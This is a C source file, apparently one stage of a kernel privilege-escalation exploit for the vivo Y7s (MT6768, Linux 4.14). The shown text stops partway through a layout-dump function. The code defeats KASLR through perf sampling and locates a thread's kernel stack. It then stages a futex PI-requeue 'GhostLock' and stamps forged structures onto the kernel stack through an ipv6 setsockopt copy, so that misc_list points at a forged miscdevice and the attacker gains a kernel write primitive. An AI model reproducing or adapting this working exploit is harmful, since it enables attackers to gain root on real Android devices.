/* g4_root_y7s.c — vivo Y7s (PD1913F / MT6768 / 4.14.186-g42c8c426e-dirty)
 * G3 STAGE ONLY: misc_list hijack write primitive ("GhostLock RA-8").
 *
 * WHAT THIS BINARY DOES (and nothing else)
 *   [0] perf SAMPLE_IP -> KASLR slide                       (per-boot)
 *   [1] 3-thread GhostLock on futex PI requeue              (canary-proven)
 *   [2] perf SP sampling -> victim kernel-stack base        (X70-ported)
 *   [3] one ipv6 greqs stamp (264 B, reject-by-construction)
 *   [4] sched_setattr(victim, SCHED_NORMAL) -> __rt_mutex_adjust_pi
 *         -> rt_mutex_adjust_prio_chain -> rb_erase_cached
 *         -> *(A)=R ; *(R)=A-8   with A = &misc_list
 *   [5] open("/dev/ion") -> misc_open walks our forged miscdevice
 *   [6] verdict via VFS-level probes (mmap -> -ENODEV) + log + park
 *
 * WHAT IT DELIBERATELY DOES NOT DO
 *   no cred patch, no kread/kwrite bridge, no init_module, no selinux,
 *   no heal of misc_list (impossible without a write primitive - see doc).
 *
 * HARD RULE: the terminal state of a HIT is "misc_list.head.next points into
 * a parked thread's kernel stack".  The device MUST be rebooted immediately
 * after the verdict; no second kernel experiment on the same boot.
 *
 * Build (zero warnings required):
 *   clang --target=aarch64-linux-android24 -O2 -Wall -o bin/g4y7s_g3 \
 *         src/g4_root_y7s.c
 *
 * Offsets, their evidence and the failure mode of every stamped byte:
 *   notes/G3-DESIGN-Y7S.md  (window table == src/g3_layout_y7s.h table)
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#include "target_y7s.h"
#include "g3_layout_y7s.h"

/* ------------------------------------------------------------------ */
/* futex ABI (mainline values; identical on X70 and y7s)              */
/* ------------------------------------------------------------------ */
#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG      128
#endif
#define FUTEX_WAIT_REQUEUE_PI   11
#define FUTEX_CMP_REQUEUE_PI    12
#define FUTEX_LOCK_PI            6
#define FUTEX_UNLOCK_PI          7
#define FUTEX_WAKE               1
#define OP_PRIV(op)             ((op) | FUTEX_PRIVATE_FLAG)

#define ROUTE_WAIT_SECONDS       2
#define ROUTE_TRIES             32
#define STAMP_WAIT_MS        20000
#define KSP_WALL_MS          12000
#define KSP_NEED_AGREE           8

/* arm64 4.14 does not expose __NR_sched_setattr in old headers */
#ifndef __NR_sched_setattr
#define __NR_sched_setattr     274
#endif
/* bionic defines this as 46 (the 42..46 socket-option family shares the
 * struct group_source_req / 264-byte copy); the fallback stays in the family. */
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif

#define G3_DEV_NODE        "/dev/ion"
#define G3_DEV_MINOR       126u
#define G3_LOG_DEFAULT     "/data/local/tmp/g4y7s_g3.log"

/* ION_IOC_FREE of this kernel: _IOWR('I', 1, 4 bytes) — read straight out of
 * ion_ioctl (0xffffff8008cb8170: mov w8,#0x4901; movk w8,#0xc004,lsl#16).
 * Only used as a *secondary* probe: a known cmd reaches the real driver, while
 * the forged fops (unlocked_ioctl == 0) short-circuits in vfs_ioctl. */
#define G3_ION_PROBE_CMD  0xC0044901u

/* ------------------------------------------------------------------ */
/* state                                                              */
/* ------------------------------------------------------------------ */
static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, waiter_waiting, owner_armed, owner_chain_done;
static atomic_int requeue_complete, waiter_wait_ok;
static atomic_int g_victim_tid;
static atomic_int g_stamp_done;      /* 0 = idle, 1 = stamped+parked, 2 = abort */
static atomic_int g_geo_pub;         /* victim -> main: geometry published    */
static atomic_int g_geo_verdict;     /* main -> victim: 1 approve, -1 reject  */
static atomic_int g_stamp_rc;        /* setsockopt() rc, logged by main       */
static atomic_int g_stamp_errno;     /* setsockopt() errno, logged by main     */
/* staging telemetry: the victim thread must not log between the futex calls
 * and the stamp (a write() would descend through the window), so it parks the
 * numbers here and main prints them afterwards. */
static atomic_int g_stage_lock_errno;   /* errno of the victim's LOCK_PI(chain) */
static atomic_int g_stage_wait_ret;     /* WAIT_REQUEUE_PI return value        */
static atomic_int g_stage_wait_errno;   /* ... and its errno                   */
static atomic_int g_stage_gates;        /* 1 = all gates ok, else packed codes */

static uint64_t g_slide;
static uint64_t g_misc_list;         /* A: runtime address of misc_list       */
static struct g3_geo g_geo;          /* filled by the victim after the probe  */
static FILE *g_log;

/* ------------------------------------------------------------------ */
/* logging: terminal + file (the file is the evidence)                */
/* ------------------------------------------------------------------ */
static void lg(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
    }
}

static void lg_sync(void)
{
    fflush(stderr);
    if (g_log) {
        fflush(g_log);
        (void)fsync(fileno(g_log));
    }
}

static uint64_t mono_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

static long futex_op(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                     uint32_t *uaddr2, uint32_t val2)
{
    return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val2);
}

static long perf_open_raw(struct perf_event_attr *a, pid_t pid, int cpu,
                          int gfd, unsigned long fl)
{
    return syscall(SYS_perf_event_open, a, pid, cpu, gfd, fl);
}

/* ------------------------------------------------------------------ */
/* [0] KASLR slide from perf SAMPLE_IP (canary-proven on this device)  */
/* ------------------------------------------------------------------ */
static int perf_kaslr_probe(int verbose_only)
{
    struct perf_event_attr a;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    size_t pgsz;
    uint64_t min_ip = ~0ULL;
    uint64_t tail = 0;
    int samples = 0;
    int fd, i;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID;
    a.exclude_kernel = 0;
    a.disabled = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    errno = 0;
    fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
    if (fd < 0) {
        lg("[perf] open errno=%d (%s)\n", errno,
           errno == EACCES ? "RESTRICT hardgate -> STOP, back to static"
                           : "unexpected -> STOP");
        return -1;
    }
    lg("[perf] open fd=%d ok\n", fd);
    if (verbose_only) { close(fd); return 0; }

    pgsz = (size_t)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) {
        lg("[perf] mmap errno=%d\n", errno);
        close(fd);
        return -1;
    }
    mp = (volatile struct perf_event_mmap_page *)ring;

    for (i = 0; i < 400 && samples < 64; i++) {
        struct timespec t = {0, 400000};
        uint64_t head;
        unsigned char *base = (unsigned char *)ring + pgsz;
        uint64_t mask = (2 * pgsz) - 1;
        (void)nanosleep(&t, NULL);
        __sync_synchronize();
        head = mp->data_head;
        __sync_synchronize();
        while (tail != head) {
            uint64_t off = tail & mask;
            struct { uint32_t type; uint16_t misc; uint16_t size; } h;
            memcpy(&h, base + off, sizeof(h));
            if (h.size < sizeof(h)) break;
            if (off + h.size > 2 * pgsz) break;
            if (h.type == PERF_RECORD_SAMPLE && h.size >= 24) {
                uint64_t ip;
                memcpy(&ip, base + off + 8, 8);
                if ((ip >> 48) == 0xFFFF) {
                    if (ip < min_ip) min_ip = ip;
                    samples++;
                }
            }
            tail += h.size;
        }
        mp->data_tail = tail;   /* without this the ring fills once and the
                                 * kernel drops every later sample */
    }
    munmap(ring, 3 * pgsz);
    close(fd);

    if (!samples) {
        lg("[perf] no kernel samples (exclude_kernel silently filtered?) -> STOP\n");
        return -1;
    }
    {
        uint64_t block = min_ip & ~0x1FFFFFULL;
        uint64_t text = block + 0x80000ULL;
        uint64_t slide = text - KIMAGE_TEXT_BASE_STATIC;
        lg("[perf] samples=%d min_ip=%#llx block=%#llx\n", samples,
           (unsigned long long)min_ip, (unsigned long long)block);
        lg("[perf] runtime _text=%#llx slide=%#llx (%s)\n",
           (unsigned long long)text, (unsigned long long)slide,
           (slide & 0x1FFFFFULL) ? "NOT 2MB-ALIGNED -> reject" : "2MB-aligned ok");
        if (slide & 0x1FFFFFULL) return -1;
        g_slide = slide;
    }
    return 1;
}

/* ------------------------------------------------------------------ */
/* [2] victim kernel-stack base via perf SP sampling                  */
/*     (ported from the X70 pilot; the only y7s-adapted constant is    */
/*      the in-page ceiling 0x3EC0 = 0x4000 - S_FRAME_SIZE(0x140))     */
/* ------------------------------------------------------------------ */
#define REG_SP 31

/* do_ipv6_setsockopt in this build (kernel/vmlinux_y7s_A11.sym); the next
 * symbol is compat_ipv6_setsockopt, so the body spans 0x13F8 bytes. */
#define Y7S_DO_IPV6_SETSOCK_STATIC 0xffffff800906871cULL
#define Y7S_DO_IPV6_SETSOCK_SPAN   0x13F8ULL
/* __arch_copy_from_user is a leaf: it runs with exactly do_ipv6_setsockopt's
 * SP, and that is where the samples actually land (the 264-byte copy is the
 * hot spot), so the copy site is measured through it.  Next symbol:
 * __arch_copy_in_user at 0xffffff8009116c40. */
#define Y7S_COPY_FROM_USER_STATIC  0xffffff80091169c0ULL
#define Y7S_COPY_FROM_USER_SPAN    0x280ULL
#define Y7S_KASLR_MAX              0x40000000ULL
#define Y7S_KASLR_STEP             0x200000ULL
#define SP_MAX                     1024
#define SP_ROUND_ITERS             120000
#define SP_ROUNDS                  40
#define KSP_MIN_HITS               3

/* ------------------------------------------------------------------ */
/* [0]+[2] SLIDE + WINDOW, measured together                           */
/*                                                                     */
/* The thread hammers the exact stamping call (MCAST_JOIN_SOURCE_GROUP */
/* with family 0 -> -EADDRNOTAVAIL) while perf samples its own kernel  */
/* stack.  For the right KASLR slide, every sample that falls inside   */
/* do_ipv6_setsockopt's body shares ONE SP word (the frame is fixed),  */
/* and that SP+0x30 is the copy target W.                              */
/*                                                                     */
/* Two device facts forced the shape of this loop:                     */
/*   - the kernel stops delivering samples after ~170 per event (ring  */
/*     flow control is not honoured for this unattached sw event), so  */
/*     the event is REOPENED every SP_ROUND_ITERS calls;               */
/*   - the "min sample IP" slide estimate is unreliable (it was off by  */
/*     0x1000000 once), so the slide is calibrated against the copy    */
/*     site instead and cross-checked against the panic-pinned waiter  */
/*     distance E-0x1E0.                                               */
/*                                                                     */
/* SAFETY: runs before the futex staging; writes 264 zero bytes at W   */
/* and touches no kernel state.                                        */
/* ------------------------------------------------------------------ */
struct sp_samp {
    uint64_t ip;
    uint64_t sp;
};

static int sp_drain(const unsigned char *base, uint64_t mask, uint64_t *tail,
                    struct sp_samp *out, int *pn, int max, int *p_alien)
{
    volatile struct perf_event_mmap_page *mp =
        (volatile struct perf_event_mmap_page *)(base - (size_t)sysconf(_SC_PAGESIZE));
    uint64_t head;
    size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
    uint32_t self_tid = (uint32_t)syscall(SYS_gettid);
    uint32_t self_pid = (uint32_t)getpid();
    int n = *pn;

    __sync_synchronize();
    head = mp->data_head;
    __sync_synchronize();
    while (*tail != head && n < max) {
        uint64_t off = *tail & mask;
        unsigned char rec[64];
        size_t first = 2 * pgsz - (size_t)off;
        struct { uint32_t type; uint16_t misc; uint16_t size; } h;
        if (first > sizeof(rec)) first = sizeof(rec);
        memcpy(rec, base + off, first);
        if (first < sizeof(rec)) {
            size_t rest = sizeof(rec) - first;
            if (rest > 2 * pgsz) rest = 2 * pgsz;
            memcpy(rec + first, base, rest);
        }
        memcpy(&h, rec, sizeof(h));
        if (h.size < 8 || h.size > 2 * pgsz) break;     /* corrupt record */
        if (h.type == PERF_RECORD_SAMPLE && h.size >= 48 && h.size <= sizeof(rec)) {
            uint64_t ip, tidw, abi, sp;
            memcpy(&ip, rec + 8, 8);
            memcpy(&tidw, rec + 16, 8);
            memcpy(&abi, rec + 24, 8);
            memcpy(&sp, rec + 32, 8);
            if ((uint32_t)(tidw & 0xFFFFFFFFu) == self_pid &&
                (uint32_t)(tidw >> 32) == self_tid && abi == 2 &&
                sp >= 0xFFFFFF8000000000ULL) {
                out[n].ip = ip;
                out[n].sp = sp;
                n++;
            } else {
                (*p_alien)++;
            }
        }
        *tail += h.size;
    }
    mp->data_tail = *tail;
    *pn = n;
    return n;
}

static int setsp_probe(uint64_t *out_copy_sp)
{
    static struct sp_samp samp[SP_MAX];
    struct perf_event_attr a;
    unsigned char buf[G3_W_SIZE];
    int sock = -1, ns = 0, alien = 0, bad_errno = 0, round, i, rc = -1;
    size_t pgsz;
    uint64_t t0;

    pgsz = (size_t)sysconf(_SC_PAGESIZE);

    sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) {
        lg("[setsp] socket errno=%d\n", errno);
        return -1;
    }
    memset(buf, 0, sizeof(buf));    /* family 0 -> never walks multicast */

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1000000;      /* 1 ms of this thread's cpu time */
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << REG_SP) | (1ULL << 32 /*PC*/);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    t0 = mono_ms();
    for (round = 0; round < SP_ROUNDS && ns < SP_MAX; round++) {
        int fd = -1;
        void *ring;
        unsigned char *base;
        uint64_t mask, tail = 0;

        for (i = 0; i < 3 && fd < 0; i++)
            fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
        if (fd < 0) {
            lg("[setsp] perf open errno=%d (round %d)\n", errno, round);
            break;
        }
        ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (ring == MAP_FAILED) {
            lg("[setsp] mmap errno=%d\n", errno);
            close(fd);
            break;
        }
        base = (unsigned char *)ring + pgsz;
        mask = 2 * pgsz - 1;

        for (i = 0; i < SP_ROUND_ITERS && ns < SP_MAX; i++) {
            int j;

            errno = 0;
            j = setsockopt(sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                           buf, (socklen_t)sizeof(buf));
            if (j != -1 || errno != EADDRNOTAVAIL) {
                bad_errno++;
                if (bad_errno <= 3)
                    lg("[setsp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
                       j, errno, EADDRNOTAVAIL);
            }
            sp_drain(base, mask, &tail, samp, &ns, SP_MAX, &alien);
        }
        munmap(ring, 3 * pgsz);
        (void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
        close(fd);
        if (mono_ms() - t0 > KSP_WALL_MS) {
            lg("[setsp] wall-clock cap at round %d samples=%d\n", round, ns);
            break;
        }
    }
    if (sock >= 0) close(sock);

    if (bad_errno) {
        lg("[setsp] the kernel did not answer -EADDRNOTAVAIL -> STOP\n");
        return -1;
    }
    lg("[setsp] samples=%d (other/foreign=%d) in %llu ms\n", ns, alien,
       (unsigned long long)(mono_ms() - t0));
    if (ns < 32) {
        lg("[setsp] too few samples -> STOP\n");
        return -1;
    }
    /* what did we actually catch? (offsets are from the static _text) */
    {
        uint64_t text = 0xffffff8008080000ULL + g_slide;
        int k;

        for (k = 0; k < 8 && k < ns; k++)
            lg("[setsp]   samp ip=%#llx (text+%#llx) sp_in_page=%#llx\n",
               (unsigned long long)samp[k].ip,
               (unsigned long long)(samp[k].ip - text),
               (unsigned long long)(samp[k].sp & 0x3FFFULL));
    }

    /* --- slide calibration (candidate slides come from the samples) ----
     * The virtual KASLR offset on this device is huge (0x167c600000 = 96 GiB),
     * so scanning a range is pointless: a sample that could be inside
     * do_ipv6_setsockopt implies exactly one 2 MiB-aligned slide.  Derive those
     * candidates and score them by how many samples agree on one SP. */
    {
        uint64_t best_slide = 0, best_sp = 0;
        int best_n = 0, best_bad = 0, runner_up = 0;

        for (i = 0; i < ns; i++) {
            uint64_t cand = (samp[i].ip - Y7S_COPY_FROM_USER_STATIC) & ~0x1FFFFFULL;
            uint64_t lo = Y7S_COPY_FROM_USER_STATIC + cand;
            uint64_t hi = lo + Y7S_COPY_FROM_USER_SPAN;
            uint64_t one = 0;
            int cnt = 0, bad = 0, k;

            if (cand > 0x4000000000ULL) continue;   /* not a plausible slide */
            for (k = 0; k < ns; k++) {
                if (samp[k].ip < lo || samp[k].ip >= hi) continue;
                if (!cnt) one = samp[k].sp;
                else if (samp[k].sp != one) bad++;
                cnt++;
            }
            if (bad) continue;
            if (cnt > best_n) {
                if (best_slide && cand != best_slide && best_n > runner_up)
                    runner_up = best_n;
                best_n = cnt;
                best_slide = cand;
                best_sp = one;
            } else if (cand != best_slide && cnt > runner_up) {
                runner_up = cnt;
            }
        }
        lg("[setsp] best candidate: slide=%#llx hits=%d runner_up=%d sp=%#llx "
           "in-page=%#llx\n",
           (unsigned long long)best_slide, best_n, runner_up,
           (unsigned long long)best_sp,
           (unsigned long long)(best_sp & 0x3FFFULL));
        if (!best_slide || best_n < KSP_MIN_HITS) {
            lg("[setsp] no usable slide candidate (need %d agreeing hits) -> "
               "STOP, nothing written\n", KSP_MIN_HITS);
            return -1;
        }
        if ((uint64_t)runner_up * 3 > (uint64_t)best_n) {
            lg("[setsp] ambiguous winners (%d vs %d) -> STOP\n",
               best_n, runner_up);
            return -1;
        }
        g_slide = best_slide;
        *out_copy_sp = best_sp;
        lg("[setsp] slide=%#llx copy_sp=%#llx hits=%d\n",
           (unsigned long long)g_slide, (unsigned long long)best_sp, best_n);
        (void)best_bad;
    }

    /* --- prove the layout against the panic-pinned waiter ------------- */
    {
        uint64_t w = *out_copy_sp + 0x30ULL;
        uint64_t e = (*out_copy_sp & ~0x3FFFULL) + G3_E_INPAGE;
        uint64_t delta = (e - 0x1E0ULL) - w;

        lg("[setsp] E=%#llx W=%#llx waiter(E-0x1e0)=%#llx delta=%#llx "
           "table=%#llx\n",
           (unsigned long long)e, (unsigned long long)w,
           (unsigned long long)(e - 0x1E0ULL), (unsigned long long)delta,
           (unsigned long long)G3_WAITER_OFF);
        if (delta != (uint64_t)G3_WAITER_OFF) {
            lg("[setsp] GREQS_TO_RT_BASE MISMATCH -> re-derive the slot table; "
               "nothing was written\n");
            return -1;
        }
        if (w + G3_W_SIZE > e) {
            lg("[setsp] window would reach past E -> STOP\n");
            return -1;
        }
    }
    rc = 0;
    return rc;
}

static void *victim_thread(void *arg)
{
    uint64_t copy_sp = 0;
    unsigned char buf[G3_W_SIZE];
    const char *why = "";
    int fd = -1, rc, serr;
    struct sched_param sp;

    (void)arg;
    atomic_store(&g_victim_tid, (int)syscall(SYS_gettid));

    /* pin SCHED_BATCH (prio 120) so the trigger's SCHED_NORMAL is a real change */
    memset(&sp, 0, sizeof(sp));
    if (syscall(SYS_sched_setscheduler, 0, SCHED_BATCH, &sp) != 0)
        lg("[victim] sched_setscheduler(BATCH) errno=%d (continuing)\n", errno);

    /* ---- [2] WINDOW, MEASURED BEFORE ANYTHING IS STAGED ------------------
     * setsp_probe() reads the SP of do_ipv6_setsockopt's frame off perf while
     * this very thread hammers the stamping call.  It has to happen first:
     * the probe's own copies rewrite the window area, and doing that after the
     * futex staging is what turned waiter->lock into NULL in run g3_run2. */
    if (setsp_probe(&copy_sp) < 0) {
        lg("[victim] window NOT measured -> ABORT before staging "
           "(nothing linked, nothing consumed)\n");
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    /* the calibration above is authoritative: recompute A from it */
    g_misc_list = Y7S_MISC_LIST_HEAD + g_slide;
    g3_geo_from_copy_sp(&g_geo, copy_sp, g_misc_list, G3_DEV_MINOR);
    g3_build(&g_geo, buf);
    if (g3_verify(&g_geo, buf, &why) != 0) {
        lg("[stamp] SELF-CHECK FAILED (%s) -> ABORT, nothing consumed\n", why);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    lg("[geo] copy_sp=%#llx E=%#llx W=%#llx waiter=%#llx A=%#llx pc=%#llx\n",
       (unsigned long long)copy_sp, (unsigned long long)g_geo.E,
       (unsigned long long)g_geo.W, (unsigned long long)g_geo.waiter,
       (unsigned long long)g_geo.A, (unsigned long long)g_geo.pc);
    lg("[geo] fake_lock=%#llx F=%#llx R=%#llx T=%#llx minor=%u "
       "family@0x08=%#06llx family@0x88=%#06llx\n",
       (unsigned long long)g_geo.fake_lock, (unsigned long long)g_geo.F,
       (unsigned long long)g_geo.R, (unsigned long long)g_geo.T, g_geo.minor,
       (unsigned long long)(g3_ld32(buf + 0x08) & 0xFFFF),
       (unsigned long long)(g3_ld32(buf + 0x88) & 0xFFFF));

    /* The socket is created here, while the stack may still be touched:
     * after the stamp this thread must never enter the kernel again. */
    fd = socket(AF_INET6, SOCK_DGRAM, 0);
    if (fd < 0) {
        lg("[victim] socket errno=%d -> ABORT, nothing staged\n", errno);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    /* two-path agreement: the stamp happens only after main has re-derived the
     * same window from the published geometry. */
    atomic_store(&g_geo_pub, 1);
    while (atomic_load(&g_geo_verdict) == 0) {
        if (atomic_load(&g_stamp_done) != 0) return NULL;
        usleep(1000);           /* still safe: nothing is linked yet */
    }
    if (atomic_load(&g_geo_verdict) < 0) {
        lg("[victim] main rejected the geometry -> ABORT before staging\n");
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    /* ---- [1] GhostLock staging ------------------------------------------
     * From here to the stamp the only kernel entries allowed on this thread
     * are the futex calls that build the ghost and finally the stamp itself.
     * Everything is published through atomics; main does all the logging. */
    if (futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
        atomic_store(&g_stage_lock_errno, errno);

    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_armed)) { usleep(1000); }

    {
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        ts.tv_sec += ROUTE_WAIT_SECONDS;
        atomic_store(&waiter_waiting, 1);
        errno = 0;
        rc = (int)futex_op(&f_wait, OP_PRIV(FUTEX_WAIT_REQUEUE_PI), 0, &ts,
                           &f_pi_target, 0);
        atomic_store(&g_stage_wait_ret, rc);
        atomic_store(&g_stage_wait_errno, errno);
        atomic_store(&waiter_wait_ok, rc == 0 ? -1 : 1);
    }
    while (atomic_load(&requeue_complete) == 0) { __asm__ __volatile__("yield"); }
    (void)futex_op(&f_pi_chain, OP_PRIV(FUTEX_UNLOCK_PI), 0, NULL, NULL, 0);
    while (atomic_load(&owner_chain_done) == 0) { __asm__ __volatile__("yield"); }

    if (atomic_load(&requeue_complete) != 1 ||
        atomic_load(&waiter_wait_ok) != 1 ||
        atomic_load(&owner_chain_done) != 1) {
        atomic_store(&g_stage_gates, (atomic_load(&requeue_complete) << 16) |
                                     (atomic_load(&waiter_wait_ok) << 8) |
                                      atomic_load(&owner_chain_done));
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    atomic_store(&g_stage_gates, 1);

    /* ---- [3] the one stamp --------------------------------------------- */

    /* clear need_resched right before the copy (X70 run-8..10 polluter fix);
     * sched_yield keeps its frame far above the window. */
    sched_yield();

    errno = 0;
    rc = setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, buf,
                    (socklen_t)sizeof(buf));
    serr = errno;

    /* ==================================================================
     * NOTHING BELOW THIS LINE MAY ENTER THE KERNEL.
     * The 264-byte copy just landed at W; every later syscall on this
     * thread descends from the stack top through W and would overwrite the
     * forged waiter/fops.  No printf/write/clock_gettime/usleep here: the
     * outcome is published through atomics only and main does the logging.
     * ================================================================== */
    atomic_store(&g_stamp_rc, rc);
    atomic_store(&g_stamp_errno, serr);
    /* -1/EADDRNOTAVAIL is the *expected* path: family1 (buf+0x08) = 0 and
     * family2 (buf+0x88) = 0, neither is AF_INET6 -> -99 by construction.
     * Any other outcome means the call did not reach the greqs copy. */
    atomic_store(&g_stamp_done, (rc == -1 && serr == EADDRNOTAVAIL) ? 1 : 2);
    for (;;) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    return NULL;
}

static void *owner_thread(void *arg)
{
    (void)arg;
    if (futex_op(&f_pi_target, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
        lg("[owner] LOCK_PI(target) errno=%d\n", errno);
    while (!atomic_load(&waiter_ready)) { usleep(1000); }
    atomic_store(&owner_armed, 1);
    errno = 0;
    {
        long r = futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
        lg("[owner] LOCK_PI(chain) ret=%ld errno=%d\n", r, errno);
        atomic_store(&owner_chain_done, r == 0 ? 1 : -1);
    }
    for (;;) { sleep(1); }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* [5] observation: VFS-level probes on a /dev/ion fd                  */
/*     NOTHING here may call read/write/getdents on a forged fd:       */
/*     write_iter is the forced fake_lock slot (see g3_poison_note).    */
/* ------------------------------------------------------------------ */
struct g3_probe {
    int lseek_err;
    int read_err;
    int ioctl_err;
    int fsync_err;
};

static void g3_probe_fd(int fd, struct g3_probe *p)
{
    char c = 0;
    uint32_t zero4 = 0;

    errno = 0;
    if (lseek(fd, 0, SEEK_SET) < 0) p->lseek_err = errno; else p->lseek_err = 0;

    errno = 0;
    if (read(fd, &c, 1) < 0) p->read_err = errno; else p->read_err = 0;

    errno = 0;
    if (ioctl(fd, G3_ION_PROBE_CMD, &zero4) < 0) p->ioctl_err = errno;
    else p->ioctl_err = 0;

    errno = 0;
    if (fsync(fd) < 0) p->fsync_err = errno; else p->fsync_err = 0;
}

static void g3_probe_print(const char *tag, const struct g3_probe *p)
{
    lg("[probe:%s] lseek=%d read=%d ioctl=%d fsync=%d\n", tag,
       p->lseek_err, p->read_err, p->ioctl_err, p->fsync_err);
}

/* ------------------------------------------------------------------ */
/* --probe-only : bring-up gate for UNVERIFIED item U1                */
/* Runs KASLR + stack-base probe in a throw-away thread and exits.     */
/* No futex, no stamp, no trigger: nothing can be consumed.            */
/* ------------------------------------------------------------------ */
static void *probe_only_thread(void *arg)
{
    uint64_t copy_sp = 0;
    (void)arg;
    if (setsp_probe(&copy_sp) != 0) {
        lg("[probe-only] copy site NOT measured -> U1 fails on this boot\n");
        return (void *)1;
    }
    {
        struct g3_geo g;
        unsigned char b[G3_W_SIZE];
        const char *why = "";
        g3_geo_from_copy_sp(&g, copy_sp, 0, G3_DEV_MINOR);
        g3_build(&g, b);
        lg("[probe-only] E=%#llx W=%#llx waiter=%#llx (waiter-W=%#llx)\n",
           (unsigned long long)g.E, (unsigned long long)g.W,
           (unsigned long long)g.waiter,
           (unsigned long long)(g.waiter - g.W));
        if (g3_verify(&g, b, &why) != 0) {
            lg("[probe-only] layout self-check failed (%s) -> U1 fails\n", why);
            return (void *)1;
        }
        lg("[probe-only] U1 PASS: window measured, waiter sits at W+%#x "
           "inside the 264-byte copy\n", G3_WAITER_OFF);
    }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* --selftest / --dump-layout : pure arithmetic, no kernel contact     */
/* ------------------------------------------------------------------ */
static int selftest(void)
{
    struct g3_geo g;
    unsigned char buf[G3_W_SIZE];
    const char *why = "";
    int i, bad = 0;

    /* synthetic but representative values (same alignment class as runtime) */
    g3_geo_from_base(&g, 0xFFFFFFC000000000ULL, 0xFFFFFF8009EAA860ULL, G3_DEV_MINOR);
    g3_build(&g, buf);
    if (g3_verify(&g, buf, &why) != 0) {
        printf("FAIL verify: %s\n", why);
        bad++;
    }
    if (g.W != g.stack_base + G3_W_INPAGE) { printf("FAIL W != base+0x3c50\n"); bad++; }
    if (g.E - g.W != 0x270ULL) { printf("FAIL E-W != 0x270\n"); bad++; }
    if (g.waiter != g.W + 0x90ULL) { printf("FAIL waiter != W+0x90\n"); bad++; }
    if (g.T + G3_T_SPAN > g.W + G3_W_SIZE) { printf("FAIL T span\n"); bad++; }
    if ((g3_ld32(buf + 0x08) & 0xFFFF) == 0x000A) { printf("FAIL family1\n"); bad++; }
    if ((g3_ld32(buf + 0x88) & 0xFFFF) == 0x000A) { printf("FAIL family2\n"); bad++; }
    if (sizeof(g3_slots) / sizeof(g3_slots[0]) != 36) {
        printf("FAIL slot count = %d (doc says 36 rows)\n",
               (int)(sizeof(g3_slots) / sizeof(g3_slots[0])));
        bad++;
    }
    /* every byte of the 264-byte copy must be covered exactly once */
    {
        unsigned char cover[G3_W_SIZE];
        memset(cover, 0, sizeof(cover));
        for (i = 0; i < G3_NSLOTS; i++) {
            unsigned b;
            for (b = 0; b < g3_slots[i].width; b++) {
                if (g3_slots[i].off + b >= G3_W_SIZE) { printf("FAIL slot %d oob\n", i); bad++; break; }
                cover[g3_slots[i].off + b]++;
            }
        }
        for (i = 0; i < (int)G3_W_SIZE; i++) {
            if (cover[i] != 1) {
                printf("FAIL byte %#x covered %u times\n", i, cover[i]);
                bad++;
            }
        }
    }
    printf("selftest: %s (%d problem(s))\n", bad ? "FAIL" : "PASS", bad);
    return bad ? 1 : 0;
}

static void dump_layout(void)
{
    struct g3_geo g;
    unsigned char buf[G3_W_SIZE];
    int i;

